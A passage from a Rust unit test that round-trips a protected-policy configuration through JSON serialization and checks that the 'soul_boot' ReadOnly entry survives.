            .insert("soul_boot".to_string(), ProtectedPolicy::ReadOnly);
        config
            .builtins
            .insert("not_a_real_key".to_string(), ProtectedPolicy::AlwaysAllow);
        let json = serde_json::to_string(&config).unwrap();
        let parsed: ProtectedPolicyConfig = serde_json::from_str(&json).unwrap();
        // The serializer keeps unknowns; read_config sanitises, but here we
        // verify the known key survives a round trip.
        assert_eq!(
            parsed.builtins.get("soul_boot").copied(),
            Some(ProtectedPolicy::ReadOnly)
        );
    }
}
